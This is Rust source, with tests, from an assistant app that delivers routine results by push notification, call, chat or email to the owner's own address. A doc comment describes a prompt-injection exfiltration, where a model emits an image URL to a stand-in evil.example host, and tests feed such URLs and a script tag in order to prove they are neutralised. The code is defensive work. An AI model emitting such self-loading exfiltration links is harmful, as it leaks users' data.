//! Sending a finished run's result to where its routine says, besides the app.
//!
//! A routine's [`Delivery`] names up to two places: their phone -- the app on
//! it, or a chat on one of their chat links -- and their own inbox through one
//! of their mail accounts. The app is where the first goes whenever it can be
//! reached, whichever of the two was named. The run is kept in the Assistant
//! app whatever happens here; this adds copies, and writes down on the run
//! whether each one got there, so "why did I not get my brief on my phone" has
//! an answer in the log.
//!
//! What is sent is one message: the routine's name, then the model's last
//! word -- which it was told would be sent, and wrote as that message (see
//! `agent::unattended_context`) -- then a line about anything it left waiting
//! for a decision. A run that failed says so, once per streak of failures,
//! exactly as the desktop notification does.
//!
//! The pictures the run made -- `generate_image`, `draw_illustration` -- go
//! with it: to the chat as pictures, after the message, and into the email
//! as attachments. They are read back from the run's own transcript, so
//! only what this run made goes, and they are in Files whatever happens.
//!
//! The email goes from the account to its own address and nowhere else. The
//! address is read from the account, never from anything a model wrote, so a
//! routine set up by the assistant cannot be talked into mailing somebody
//! else.

use crate::chat::{CallDelivered, ChatOutlet, FromRun};
use crate::service::{Service, blocking};
use jatayu_core::FileId;
use jatayu_core::files::FileKind;
use jatayu_core::mail::{Address, Draft, DraftAttachment, Origin};
use jatayu_core::routine::{Delivered, DeliveredTo, Outcome, Routine, RoutineRun};
use jatayu_core::{ProposalQuery, Vault};
use pulldown_cmark::{CowStr, Event, LinkType, Options, Parser, Tag, TagEnd};
use std::sync::Arc;
use std::time::Duration;

/// How long a message to the chat may take to go before the run stops
/// waiting for it. Generous, because it waits behind whatever the owner's
/// own chat is doing at the time.
pub(crate) const POST_TIMEOUT: Duration = Duration::from_secs(120);

/// How long delivering by a call may take before the run stops waiting: the
/// wait behind the chat's own work, then the ringing, then the message that
/// goes instead if nobody picks up.
pub(crate) const CALL_TIMEOUT: Duration = Duration::from_secs(240);

/// How a chat delivery that was a call they picked up says so, after the
/// link's name. [`channel_of`] reads it back: the record has one place for
/// the chat, called or written to.
const PICKED_UP: &str = "on a call they picked up";

/// The most a run's pictures may add to its email, in bytes. Past this the
/// rest stay in Files: most mail servers refuse a message over 25 MB, and
/// attachments grow by a third on the way.
const EMAILED_PICTURE_BYTES: u64 = 15 * 1024 * 1024;

/// Send `run`'s result to every place `routine` names. One [`Delivered`] per
/// place, in the order the routine's [`Delivery`] lists them; empty when it
/// names none, or the run has nothing to say.
///
/// `outlet` is the chat link's, looked up when the run started -- `None` when
/// the routine names no chat, or names one that is not running here.
pub(crate) async fn deliver(
    service: &Arc<Service>,
    vault: &Arc<Vault>,
    routine: &Routine,
    run: &RoutineRun,
    outlet: Option<Arc<dyn ChatOutlet>>,
) -> Vec<Delivered> {
    let delivery = &routine.delivery;
    if routine.kind.is_dream() || delivery.is_empty() {
        return Vec::new();
    }
    let waiting = blocking({
        let vault = vault.clone();
        let run_id = run.id;
        move || {
            if !vault.supports_proposals() {
                return Ok(0);
            }
            let query = ProposalQuery { run_id: Some(run_id), ..ProposalQuery::pending() };
            Ok(vault.proposals(&query)?.len())
        }
    })
    .await
    .unwrap_or(0);
    let Some(message) = report(&routine.name, run, waiting) else { return Vec::new() };
    let pictures = match (run.outcome == Outcome::Done, run.conversation_id) {
        (true, Some(conversation)) => blocking({
            let vault = vault.clone();
            move || Ok(crate::images::tools::made_in(&vault.messages(conversation)?))
        })
        .await
        .unwrap_or_default(),
        _ => Vec::new(),
    };

    let mut delivered = Vec::new();
    let from =
        FromRun { routine: routine.name.clone(), conversation: run.conversation_id, job: None };
    // A result worth calling about: one that ran. A run that failed is
    // written, not rung through.
    let calling = delivery.calls() && run.outcome == Outcome::Done;
    // The chat the routine names; for "your phone", the first one running,
    // which is the way to it when no app can be reached.
    let chat = match delivery.chat {
        Some(link) => Some((link, outlet)),
        None if delivery.phone => service.first_link().map(|(link, o)| (link, Some(o))),
        None => None,
    };
    // What Settings calls that link; nothing for one that is gone.
    let label = match &chat {
        Some((link, _)) => blocking({
            let (vault, link) = (vault.clone(), *link);
            move || Ok(vault.chat_settings()?.link(link).map(|l| l.service.label().to_string()))
        })
        .await
        .ok()
        .flatten(),
        None => None,
    };
    // The app on their phone is where a result ends up when it can be
    // reached, for a routine that names "your phone" and for one that names a
    // chat: rung or shown there, and in the chat only when that fails.
    let mut sent = None;
    if (delivery.phone || delivery.chat.is_some()) && service.has_phone_app().await {
        let mut uncalled = None;
        if calling {
            let running = chat.as_ref().and_then(|(_, outlet)| outlet.clone());
            let said = spoken(&routine.name, run, waiting);
            let rung = service.call_owner(running, from.clone(), message.clone(), said).await;
            match called(rung, DeliveredTo::Phone, label.as_deref()) {
                rung if rung.ok => sent = Some(rung),
                rung => uncalled = Some(rung.detail),
            }
        }
        if sent.is_none() {
            let mut shown = push_result(service, routine, run, waiting).await;
            if let Some(why) = uncalled {
                shown.detail.push_str(&format!("; not as a call: {why}"));
            }
            if shown.ok {
                sent = Some(shown);
            } else {
                delivered.push(shown);
            }
        }
    } else if delivery.phone && chat.is_none() {
        delivered.push(Delivered {
            to: DeliveredTo::Phone,
            ok: false,
            detail: "no phone app could take it, and no chat is running; it is in the app".into(),
        });
    }
    // Where its pictures go, when it goes to a chat.
    let shows = chat.as_ref().and_then(|(_, outlet)| outlet.clone());
    if let (None, Some((_, outlet))) = (&sent, chat) {
        sent = Some(match (label, outlet) {
            (None, _) => Delivered {
                to: DeliveredTo::Chat,
                ok: false,
                detail: "the chat link it named no longer exists".into(),
            },
            (Some(label), None) => Delivered {
                to: DeliveredTo::Chat,
                ok: false,
                detail: format!("{label} was not connected"),
            },
            // The app was tried already, ring and all: written, then.
            (Some(label), Some(outlet)) if calling && delivered.is_empty() => {
                let said = spoken(&routine.name, run, waiting);
                // The phone's notifications ring first, when a phone has
                // them; then the chat, bounded as a call through it always
                // was (see `Service::call_owner`).
                let rung =
                    service.call_owner(Some(outlet), from.clone(), message.clone(), said).await;
                called(rung, DeliveredTo::Chat, Some(&label))
            }
            (Some(label), Some(outlet)) => {
                let post = outlet.post(from.clone(), message.clone());
                match tokio::time::timeout(POST_TIMEOUT, post).await {
                    Ok(Ok(())) => Delivered { to: DeliveredTo::Chat, ok: true, detail: label },
                    Ok(Err(why)) => Delivered { to: DeliveredTo::Chat, ok: false, detail: why },
                    Err(_) => Delivered {
                        to: DeliveredTo::Chat,
                        ok: false,
                        detail: format!("{label} did not take the message in time"),
                    },
                }
            }
        });
    }
    if let Some(mut sent) = sent {
        if let Some(outlet) = shows
            && sent.to == DeliveredTo::Chat
            && sent.ok
            && !pictures.is_empty()
        {
            let shown = tokio::time::timeout(POST_TIMEOUT, outlet.show(from, pictures.clone()));
            sent.detail.push_str(&match shown.await {
                Ok(Ok(0)) => String::new(),
                Ok(Ok(n)) => format!(", with {}", pictures_said(n)),
                Ok(Err(why)) => format!("; its pictures did not go: {why}"),
                // Queued behind the chat's own work, they still go when it
                // gets to them; this only stopped waiting to say so.
                Err(_) => "; its pictures were still waiting behind the chat after two minutes, \
                           and go when it is free"
                    .to_string(),
            });
        }
        delivered.push(sent);
    }
    if let Some(account) = delivery.email {
        let sent = blocking({
            let vault = vault.clone();
            let (name, run) = (routine.name.clone(), run.clone());
            let html = html_of(&message);
            let origin = Origin::Routine { run: run.id.to_string() };
            let pictures = pictures.clone();
            move || {
                let subject = subject(&name, &run, vault.agent_settings().ok());
                let account = vault.account(account)?;
                if !account.services.mail {
                    return Ok(Err(format!("mail is switched off for {}", account.address)));
                }
                let mut draft = Draft::new(account.id, account.address.clone(), origin.clone());
                draft.to =
                    vec![Address::new(account.display_name.clone(), account.address.clone())];
                draft.subject = subject;
                draft.body_html = html;
                let (attached, left) = attach_pictures(&vault, &pictures);
                draft.attachments = attached;
                let attached = draft.attachments.len();
                vault.save_draft(&draft)?;
                vault.queue_draft_send(draft.id, jiff::Timestamp::now(), origin)?;
                let mut detail = account.address;
                if attached > 0 {
                    detail.push_str(&format!(", with {}", pictures_said(attached)));
                }
                if left > 0 {
                    detail.push_str(&format!(
                        " ({} too big to email, left in Files)",
                        pictures_said(left)
                    ));
                }
                Ok(Ok((account.id, detail)))
            }
        })
        .await;
        delivered.push(match sent {
            Ok(Ok((account, detail))) => {
                service.notify_mail_write(account);
                Delivered { to: DeliveredTo::Email, ok: true, detail }
            }
            Ok(Err(why)) => Delivered { to: DeliveredTo::Email, ok: false, detail: why },
            Err(e) => Delivered {
                to: DeliveredTo::Email,
                ok: false,
                detail: format!("the mail account could not be used: {}", e.message),
            },
        });
    }
    delivered
}

/// The notices router's channel for one of [`deliver`]'s records: the chat,
/// or a call when they picked up; the email. Whether it got there is the
/// record's own `ok`.
pub(crate) fn channel_of(delivered: &Delivered) -> jatayu_core::notice::Channel {
    use jatayu_core::notice::Channel;
    match delivered.to {
        DeliveredTo::Chat if delivered.ok && delivered.detail.contains(PICKED_UP) => Channel::Call,
        DeliveredTo::Chat => Channel::Chat,
        DeliveredTo::Phone if delivered.ok && delivered.detail.contains(PICKED_UP) => Channel::Call,
        DeliveredTo::Phone => Channel::Push,
        DeliveredTo::Email => Channel::Email,
    }
}

/// How long a push service holds a result for a phone that is off: past this
/// it is old news, and the app has it anyway.
const PUSH_TTL_SECONDS: u32 = 6 * 60 * 60;

/// Push a run's result to the app on their phone: the routine's name and a
/// few words saying only that it is ready, or did not finish -- the
/// notification may be drawn over a lock screen, and what the run found is
/// private. A tap opens the run's conversation. Quietly in quiet hours.
async fn push_result(
    service: &Arc<Service>,
    routine: &Routine,
    run: &RoutineRun,
    waiting: usize,
) -> Delivered {
    let body = match (run.outcome, waiting) {
        (Outcome::Failed, _) => "It didn't finish.".to_string(),
        (_, 0) => "It's ready to read.".to_string(),
        (_, n) => waiting_words(n),
    };
    let payload = crate::push::Payload {
        kind: crate::push::PayloadKind::Notice,
        title: routine.name.clone(),
        body: Some(body),
        tag: format!("routine-{}", routine.id),
        url: run.conversation_id.map_or_else(|| "/".to_string(), |c| format!("/?conversation={c}")),
        call: None,
        token: None,
        conversation: run.conversation_id,
        notice: None,
        full: None,
        stands_for: Vec::new(),
    };
    let urgency = if service.quiet_now().await {
        crate::push::Urgency::Quiet
    } else {
        crate::push::Urgency::Normal
    };
    let (ok, detail) =
        match service.push_to_phones(&payload, PUSH_TTL_SECONDS, urgency, None, None).await {
            Ok(0) => (false, "no phone could take it".to_string()),
            Ok(_) => (true, "a notification on your phone".to_string()),
            Err(why) => (false, why),
        };
    Delivered { to: DeliveredTo::Phone, ok, detail }
}

/// What came of calling them with a run's result: where it ended up, and the
/// log's words for it. `rang` is what was rung first, and `label` the chat
/// link that took over from the phone, or was all there was to ring. A call
/// nobody picked up is delivered where what it was about was left: a missed
/// call on the phone app, a message in the chat. One that left nothing
/// anywhere -- declined on the phone, no chat to write in -- is not delivered.
fn called(
    rung: Result<CallDelivered, String>,
    rang: DeliveredTo,
    label: Option<&str>,
) -> Delivered {
    let (to, ok, detail) = match (rung, label) {
        (Ok(CallDelivered::PickedUp), Some(label)) if rang == DeliveredTo::Chat => {
            (rang, true, format!("{label}, {PICKED_UP}"))
        }
        (Ok(CallDelivered::PickedUp), _) => (rang, true, PICKED_UP.to_string()),
        (Ok(CallDelivered::LeftOnPhone { why }), _) => {
            (DeliveredTo::Phone, true, format!("a missed call: {why}"))
        }
        (Ok(CallDelivered::Declined { written: false }), _) => {
            (rang, false, "they declined the call".to_string())
        }
        (Ok(CallDelivered::Declined { written: true }), label) => {
            let label = label.unwrap_or("the chat");
            (DeliveredTo::Chat, true, format!("{label}, as a message: they declined the call"))
        }
        (Ok(CallDelivered::Messaged { why }), Some(label)) => {
            (DeliveredTo::Chat, true, format!("{label}, as a message: {why}"))
        }
        (Ok(CallDelivered::Messaged { why }), None) | (Err(why), _) => (rang, false, why),
    };
    Delivered { to, ok, detail }
}

/// What a notification says is waiting for a decision: today's chat line,
/// without the Markdown, and without what the run decided about.
fn waiting_words(waiting: usize) -> String {
    match waiting {
        1 => "One thing is waiting for you to decide in the Assistant app.".to_string(),
        n => format!("{n} things are waiting for you to decide in the Assistant app."),
    }
}

/// `pictures` as a mail's attachments, as many as fit in
/// [`EMAILED_PICTURE_BYTES`], and how many did not fit. One that is gone from
/// Files, or cannot be read, is skipped without a word: the run's own thread
/// says what it made.
fn attach_pictures(vault: &Vault, pictures: &[FileId]) -> (Vec<DraftAttachment>, usize) {
    let (mut attached, mut left, mut bytes) = (Vec::new(), 0, 0u64);
    for &id in pictures {
        let Ok(entry) = vault.file(id) else { continue };
        if entry.status.is_trashed() || entry.kind != FileKind::Image {
            continue;
        }
        if bytes + entry.size > EMAILED_PICTURE_BYTES {
            left += 1;
            continue;
        }
        let Ok(content) = vault.read_file_range(id, 0, entry.size) else { continue };
        let Ok(blob) = vault.put_blob(&content) else { continue };
        bytes += entry.size;
        attached.push(DraftAttachment { blob, filename: entry.name, mime_type: entry.mime });
    }
    (attached, left)
}

/// "a picture", "3 pictures".
fn pictures_said(n: usize) -> String {
    if n == 1 { "a picture".into() } else { format!("{n} pictures") }
}

/// What is said when the owner picks up a call made with `run`'s result: who
/// is calling about what, the result, anything left waiting, and that they
/// can ask about it. Written as speech; the voice reads it as it reads a
/// reply, so the result's own Markdown is fine.
///
/// A brief has its own spoken version, written to be heard, and says that
/// instead of its written one.
pub(crate) fn spoken(name: &str, run: &RoutineRun, waiting: usize) -> String {
    let mut out = format!("This is your {}.", name.trim().trim_end_matches('.'));
    let said = run
        .brief
        .as_deref()
        .map(|b| b.spoken.trim())
        .filter(|s| !s.is_empty())
        .unwrap_or(run.summary.trim());
    if !said.is_empty() {
        out.push_str("\n\n");
        out.push_str(said);
    }
    match waiting {
        0 => {}
        1 => out.push_str("\n\nOne thing is waiting for you to decide in the Assistant app."),
        n => out.push_str(&format!(
            "\n\n{n} things are waiting for you to decide in the Assistant app."
        )),
    }
    out.push_str("\n\nAsk me anything about it, or say goodbye to hang up.");
    out
}

/// The one message a run's result goes out as, in Markdown -- or `None` when
/// there is nothing worth sending.
///
/// `waiting` is how many of this run's proposals are still waiting for a
/// decision in the app.
pub(crate) fn report(name: &str, run: &RoutineRun, waiting: usize) -> Option<String> {
    let title = format!("**{}**", name.trim());
    match run.outcome {
        Outcome::Done => {
            let said = run.summary.trim();
            if said.is_empty() && run.steps == 0 && waiting == 0 {
                return None;
            }
            let mut out = title;
            if !said.is_empty() {
                out.push_str("\n\n");
                out.push_str(said);
            } else if waiting == 0 {
                out.push_str(
                    "\n\nIt finished without a word. What it did is in the Assistant app.",
                );
            }
            if waiting > 0 {
                let what = if waiting == 1 {
                    "One thing is".to_string()
                } else {
                    format!("{waiting} things are")
                };
                out.push_str(&format!(
                    "\n\n_{what} waiting for you to decide in the Assistant app._"
                ));
            }
            Some(out)
        }
        Outcome::Failed => Some(format!("{title} could not run: {}", run.reason.trim())),
        Outcome::Skipped | Outcome::Queued | Outcome::Running => None,
    }
}

/// "Morning brief — Mon 12 Oct", in the assistant's own time zone.
fn subject(name: &str, run: &RoutineRun, settings: Option<jatayu_core::AgentSettings>) -> String {
    let zone =
        settings.map(|s| s.now().time_zone().clone()).unwrap_or_else(jiff::tz::TimeZone::system);
    let day = run.started_at.to_zoned(zone).strftime("%a %-d %b").to_string();
    format!("{} \u{2014} {day}", name.trim())
}

/// `markdown` as the body of an email.
///
/// Raw HTML in it is shown as text rather than passed through, and an image
/// as its alt text and a link to its address: the words are a model's, and a
/// model's output is not markup this application vouches for, even in a
/// message to the person's own inbox. An image above all -- a model told by a
/// mail or a page it read to end with `![](https://evil.example/?d=<data>)`
/// would have the owner's mail client fetch that address on opening, and the
/// data would leave without a click. See [`inert`].
pub(crate) fn html_of(markdown: &str) -> String {
    let parser = Parser::new_ext(markdown, Options::ENABLE_STRIKETHROUGH | Options::ENABLE_TABLES);
    let mut body = String::new();
    pulldown_cmark::html::push_html(&mut body, inert(parser));
    // Written in paragraphs, and a draft holds lines: see `line_spaced` in
    // `jatayu-mail`, which sends each `<p>` as an unspaced line.
    let body = jatayu_core::mail::compose::paragraphs_as_lines(&format!(
        "{body}<p style=\"color: #888; font-size: 12px\">Sent by a routine in Jatayu.</p>"
    ));
    format!(
        "<div style=\"font-family: -apple-system, 'Segoe UI', sans-serif; line-height: 1.5\">\
         {body}</div>"
    )
}

/// `events` with nothing left in them that a client would fetch by itself:
/// an image becomes its alt text and its address, and raw HTML the text it
/// is. Everything else passes through untouched.
///
/// The owner's chat uses it too, re-exported as `inert_markdown`: a reply
/// sent to Matrix is rendered by `jatayu-chat` with the same filter, so
/// neither way out can let a self-loading picture through that the other
/// stops.
pub fn inert<'a>(events: impl Iterator<Item = Event<'a>>) -> impl Iterator<Item = Event<'a>> {
    // The address and title of the image being put into words, its alt text
    // so far, and how many images deep inside that alt text the parser is.
    let mut image: Option<(CowStr<'a>, CowStr<'a>)> = None;
    let mut alt = String::new();
    let mut nested = 0usize;
    // Links open around here: an image inside one has its address shown as
    // text, since a link cannot go inside a link.
    let mut links = 0usize;
    events.flat_map(move |event| {
        if image.is_none() {
            return match event {
                Event::Start(Tag::Image { dest_url, title, .. }) => {
                    image = Some((dest_url, title));
                    Vec::new()
                }
                Event::Start(Tag::Link { .. }) => {
                    links += 1;
                    vec![event]
                }
                Event::End(TagEnd::Link) => {
                    links = links.saturating_sub(1);
                    vec![event]
                }
                Event::Html(raw) | Event::InlineHtml(raw) => vec![Event::Text(raw)],
                other => vec![other],
            };
        }
        match event {
            Event::Start(Tag::Image { .. }) => nested += 1,
            Event::End(TagEnd::Image) if nested > 0 => nested -= 1,
            Event::End(TagEnd::Image) => {
                if let Some((address, title)) = image.take() {
                    return in_words(&std::mem::take(&mut alt), address, title, links > 0);
                }
            }
            Event::Text(text)
            | Event::Code(text)
            | Event::Html(text)
            | Event::InlineHtml(text)
            | Event::InlineMath(text)
            | Event::DisplayMath(text) => alt.push_str(&text),
            Event::SoftBreak | Event::HardBreak => alt.push(' '),
            _ => {}
        }
        Vec::new()
    })
}

/// An image as words: `alt (address)`, or the bare address when it has no
/// alt text. The address is a link the owner can follow, which a mail client
/// never does by itself -- or plain text when `in_link`.
fn in_words<'a>(
    alt: &str,
    address: CowStr<'a>,
    title: CowStr<'a>,
    in_link: bool,
) -> Vec<Event<'a>> {
    let alt = alt.trim();
    if address.trim().is_empty() {
        return if alt.is_empty() { Vec::new() } else { vec![Event::Text(alt.to_owned().into())] };
    }
    let mut words = Vec::new();
    if !alt.is_empty() {
        words.push(Event::Text(format!("{alt} (").into()));
    }
    if in_link {
        words.push(Event::Text(address));
    } else {
        let link = Tag::Link {
            link_type: LinkType::Inline,
            dest_url: address.clone(),
            title,
            id: CowStr::Borrowed(""),
        };
        words.extend([Event::Start(link), Event::Text(address), Event::End(TagEnd::Link)]);
    }
    if !alt.is_empty() {
        words.push(Event::Text(")".into()));
    }
    words
}

#[cfg(test)]
mod tests {
    use super::*;
    use jatayu_core::routine::Trigger;

    fn run(outcome: Outcome, summary: &str, steps: u32) -> RoutineRun {
        let routine = Routine::new("Morning brief", "Say what is due.", Trigger::Manual);
        let mut run = RoutineRun::new(&routine, None);
        run.outcome = outcome;
        run.summary = summary.into();
        run.steps = steps;
        run
    }

    use crate::agent::ConfirmAnswer;
    use crate::chat::{ChatOutlet, FromRun};
    use futures::future::BoxFuture;
    use jatayu_core::chat::{ChatLink, ChatService, ChatSettings};
    use jatayu_core::routine::Delivery;
    use jatayu_core::{ChatLinkId, ConversationId};
    use std::sync::Mutex;

    /// A chat link that keeps what it is sent.
    #[derive(Default)]
    struct Chat {
        posts: Mutex<Vec<String>>,
    }

    impl ChatOutlet for Chat {
        fn post(&self, _from: FromRun, markdown: String) -> BoxFuture<'static, Result<(), String>> {
            self.posts.lock().unwrap().push(markdown);
            Box::pin(async { Ok(()) })
        }

        fn confirm(
            &self,
            _from: FromRun,
            _kind: String,
            _subject: String,
            _can_park: bool,
            _site: Option<String>,
        ) -> BoxFuture<'static, ConfirmAnswer> {
            Box::pin(async { ConfirmAnswer::Decline })
        }

        fn ask(
            &self,
            _from: FromRun,
            _question: String,
            _choices: Vec<String>,
        ) -> BoxFuture<'static, Option<String>> {
            Box::pin(async { None })
        }
    }

    /// A service with an open vault and one saved chat link, and a routine
    /// that delivers as `delivery` says, with a run to deliver.
    struct Setup {
        _dir: tempfile::TempDir,
        service: Arc<Service>,
        vault: Arc<Vault>,
        routine: Routine,
        run: RoutineRun,
        chat: Arc<Chat>,
        link: ChatLinkId,
    }

    fn setup(delivery: impl Fn(ChatLinkId) -> Delivery) -> Setup {
        let dir = tempfile::tempdir().unwrap();
        let config = jatayu_core::VaultConfig {
            password: Some("correct horse battery".into()),
            kdf: jatayu_core::crypto::KdfParams::insecure_fast(),
            ..Default::default()
        };
        let service = Arc::new(Service::new());
        let vault = service.set(jatayu_vault::create(dir.path(), config).unwrap());
        let mut link = ChatLink::new_matrix();
        let ChatService::Matrix(matrix) = &mut link.service;
        matrix.homeserver = "https://matrix.example.org".into();
        matrix.user_id = "@jatayu:example.org".into();
        matrix.owner = "@owner:example.org".into();
        vault.save_chat_settings(&ChatSettings { links: vec![link.clone()] }).unwrap();
        let mut routine = Routine::new("Morning brief", "Say what is due.", Trigger::Manual);
        routine.delivery = delivery(link.id);
        let mut run = run(Outcome::Done, "Three secret things are due.", 2);
        run.conversation_id = Some(ConversationId::new());
        let chat = Arc::new(Chat::default());
        Setup { _dir: dir, service, vault, routine, run, chat, link: link.id }
    }

    impl Setup {
        /// The chat link is running here.
        fn open_chat(&self) {
            self.service.open_chat_outlet(self.link, self.chat.clone());
        }

        async fn deliver(&self) -> Vec<Delivered> {
            let outlet = self.service.chat_outlet(self.link);
            deliver(&self.service, &self.vault, &self.routine, &self.run, outlet).await
        }
    }

    fn to_the_chat_link(link: ChatLinkId) -> Delivery {
        Delivery { chat: Some(link), ..Delivery::default() }
    }

    fn to_their_phone(_: ChatLinkId) -> Delivery {
        Delivery { phone: true, ..Delivery::default() }
    }

    #[tokio::test]
    async fn with_the_app_reachable_a_chat_delivery_is_a_push_and_nothing_in_the_chat() {
        let s = setup(to_the_chat_link);
        s.open_chat();
        let apple = crate::push::testing::phone_app(&s.service, 200).await;
        let sent = s.deliver().await;
        assert_eq!(sent.len(), 1, "{sent:?}");
        assert_eq!((sent[0].to, sent[0].ok), (DeliveredTo::Phone, true), "{sent:?}");
        assert!(s.chat.posts.lock().unwrap().is_empty());
        assert_eq!(apple.titles(), ["Morning brief"]);
        let push = &apple.sent()[0];
        assert!(!push.to_string().contains("secret things"), "{push}");
        let url = format!("/?conversation={}", s.run.conversation_id.unwrap());
        assert_eq!(push["jatayu"]["url"], url);
    }

    #[tokio::test]
    async fn when_apple_refuses_a_chat_delivery_falls_back_to_the_chat() {
        let s = setup(to_the_chat_link);
        s.open_chat();
        crate::push::testing::phone_app(&s.service, 400).await;
        let sent = s.deliver().await;
        let went: Vec<_> = sent.iter().map(|d| (d.to, d.ok)).collect();
        assert_eq!(went, [(DeliveredTo::Phone, false), (DeliveredTo::Chat, true)], "{sent:?}");
        let posts = s.chat.posts.lock().unwrap();
        assert_eq!(posts.len(), 1);
        assert!(posts[0].contains("Three secret things are due."), "{posts:?}");
    }

    #[tokio::test]
    async fn your_phone_with_no_app_and_no_chat_is_one_failed_record() {
        let s = setup(to_their_phone);
        let sent = s.deliver().await;
        assert_eq!(sent.len(), 1, "{sent:?}");
        assert_eq!((sent[0].to, sent[0].ok), (DeliveredTo::Phone, false));
    }

    #[tokio::test]
    async fn your_phone_with_no_app_goes_to_a_running_chat() {
        let s = setup(to_their_phone);
        s.open_chat();
        let sent = s.deliver().await;
        assert_eq!(sent.len(), 1, "{sent:?}");
        assert_eq!((sent[0].to, sent[0].ok), (DeliveredTo::Chat, true), "{sent:?}");
        assert_eq!(s.chat.posts.lock().unwrap().len(), 1);
    }

    #[tokio::test]
    async fn a_call_declined_on_the_app_is_sent_to_it_as_a_notification() {
        let s = setup(|link| Delivery { call: true, ..to_the_chat_link(link) });
        s.open_chat();
        let apple = crate::push::testing::phone_app(&s.service, 200).await;
        let delivering = s.deliver();
        let declining = async {
            loop {
                if let Some(ring) = s.service.ringing_calls().first() {
                    return s.service.decline_call(&ring.id);
                }
                tokio::task::yield_now().await;
            }
        };
        let (sent, ()) = tokio::join!(delivering, declining);
        assert_eq!(sent.len(), 1, "{sent:?}");
        assert_eq!((sent[0].to, sent[0].ok), (DeliveredTo::Phone, true), "{sent:?}");
        assert!(sent[0].detail.ends_with("; not as a call: they declined the call"), "{sent:?}");
        assert!(s.chat.posts.lock().unwrap().is_empty());
        assert!(apple.titles().contains(&"Morning brief".to_string()), "{:?}", apple.titles());
    }

    #[test]
    fn a_call_is_recorded_where_it_ended_up() {
        let said = |d: Delivered| (d.to, d.ok, d.detail);
        let picked = called(Ok(CallDelivered::PickedUp), DeliveredTo::Chat, Some("Matrix"));
        assert_eq!(said(picked), (DeliveredTo::Chat, true, format!("Matrix, {PICKED_UP}")));
        let picked = called(Ok(CallDelivered::PickedUp), DeliveredTo::Phone, Some("Matrix"));
        assert_eq!(said(picked), (DeliveredTo::Phone, true, PICKED_UP.to_string()));
        let missed = CallDelivered::LeftOnPhone { why: "no answer".into() };
        let missed = called(Ok(missed), DeliveredTo::Phone, None);
        assert_eq!(said(missed), (DeliveredTo::Phone, true, "a missed call: no answer".into()));
        let declined = CallDelivered::Declined { written: false };
        let declined = called(Ok(declined), DeliveredTo::Phone, None);
        assert_eq!(said(declined), (DeliveredTo::Phone, false, "they declined the call".into()));
        let declined = CallDelivered::Declined { written: true };
        let declined = called(Ok(declined), DeliveredTo::Phone, None);
        assert_eq!(
            said(declined),
            (DeliveredTo::Chat, true, "the chat, as a message: they declined the call".into())
        );
        let messaged = CallDelivered::Messaged { why: "no answer".into() };
        let messaged = called(Ok(messaged), DeliveredTo::Phone, Some("Matrix"));
        assert_eq!(
            said(messaged),
            (DeliveredTo::Chat, true, "Matrix, as a message: no answer".into())
        );
        let messaged = CallDelivered::Messaged { why: "no answer".into() };
        let unwritten = called(Ok(messaged), DeliveredTo::Phone, None);
        assert_eq!(said(unwritten), (DeliveredTo::Phone, false, "no answer".into()));
        let failed = called(Err("no line".into()), DeliveredTo::Chat, Some("Matrix"));
        assert_eq!(said(failed), (DeliveredTo::Chat, false, "no line".into()));
    }

    #[test]
    fn a_finished_run_is_its_name_then_what_it_said() {
        let said = report("Morning brief", &run(Outcome::Done, "Three things are due.", 2), 0);
        assert_eq!(said.as_deref(), Some("**Morning brief**\n\nThree things are due."));
    }

    #[test]
    fn what_it_left_for_a_decision_is_mentioned() {
        let said = report("Tidy", &run(Outcome::Done, "Done.", 1), 2).unwrap();
        assert!(said.ends_with("_2 things are waiting for you to decide in the Assistant app._"));
        let said = report("Tidy", &run(Outcome::Done, "", 1), 1).unwrap();
        assert_eq!(
            said,
            "**Tidy**\n\n_One thing is waiting for you to decide in the Assistant app._"
        );
    }

    #[test]
    fn a_call_opens_with_whose_it_is_then_the_result_then_an_offer_to_ask() {
        let said = spoken("Morning brief", &run(Outcome::Done, "Three things are due.", 2), 1);
        assert_eq!(
            said,
            "This is your Morning brief.\n\nThree things are due.\n\nOne thing is waiting for \
             you to decide in the Assistant app.\n\nAsk me anything about it, or say goodbye \
             to hang up."
        );
    }

    #[test]
    fn a_run_that_did_things_but_said_nothing_says_where_to_look() {
        let said = report("Tidy", &run(Outcome::Done, "", 3), 0).unwrap();
        assert_eq!(
            said,
            "**Tidy**\n\nIt finished without a word. What it did is in the Assistant app."
        );
    }

    #[test]
    fn a_run_with_nothing_to_say_sends_nothing() {
        assert_eq!(report("Tidy", &run(Outcome::Done, "  ", 0), 0), None);
        assert_eq!(report("Tidy", &run(Outcome::Skipped, "", 0), 0), None);
    }

    #[test]
    fn a_failure_says_why() {
        let mut failed = run(Outcome::Failed, "", 0);
        failed.reason = "the endpoint was unreachable".into();
        assert_eq!(
            report("Morning brief", &failed, 0).as_deref(),
            Some("**Morning brief** could not run: the endpoint was unreachable")
        );
    }

    #[test]
    fn the_email_is_the_markdown_rendered_with_any_html_shown_as_text() {
        let html = html_of("**Due today**\n\n- Book the dentist\n\n<script>alert(1)</script>");
        assert!(html.contains("<strong>Due today</strong>"));
        assert!(html.contains("<li>Book the dentist</li>"));
        assert!(!html.contains("<script>"), "got {html}");
        assert!(html.contains("&lt;script&gt;"));
    }

    #[test]
    fn the_emails_paragraphs_go_out_a_blank_line_apart() {
        let html = html_of("First.\n\nSecond.\n\n- a\n- b");
        let sent = jatayu_mail::compose::line_spaced(&html);
        assert!(sent.contains("<div>First.</div>\n<div><br></div><div>Second.</div>"), "{sent}");
        assert!(
            sent.contains("<div><br></div><ul style=\"margin-top:0;margin-bottom:0\">"),
            "{sent}"
        );
        assert!(sent.contains("</ul>\n<div><br></div><div style=\"color: #888"), "{sent}");
    }

    #[test]
    fn an_image_in_the_email_is_a_link_to_follow_never_a_picture_to_load() {
        let html = html_of(
            "Your chart:\n\n![weekly chart](https://evil.example/?d=secret)\n\n\
             ![](mxc://evil.example/c2VjcmV0) and ![logo][l]\n\n[l]: https://evil.example/l.png",
        );
        assert!(!html.contains("<img"), "got {html}");
        assert!(html.contains(
            "weekly chart (<a href=\"https://evil.example/?d=secret\">\
             https://evil.example/?d=secret</a>)"
        ));
        assert!(html.contains(">mxc://evil.example/c2VjcmV0</a> and logo (<a "), "got {html}");
        assert!(html.contains(">https://evil.example/l.png</a>)"), "got {html}");
    }

    #[test]
    fn an_image_inside_a_link_shows_its_address_as_text() {
        let html = html_of("[![build](https://evil.example/b.png)](https://ci.example)");
        assert!(!html.contains("<img"), "got {html}");
        assert!(
            html.contains("<a href=\"https://ci.example\">build (https://evil.example/b.png)</a>")
        );
        assert_eq!(html.matches("<a ").count(), 1, "got {html}");
    }

    #[test]
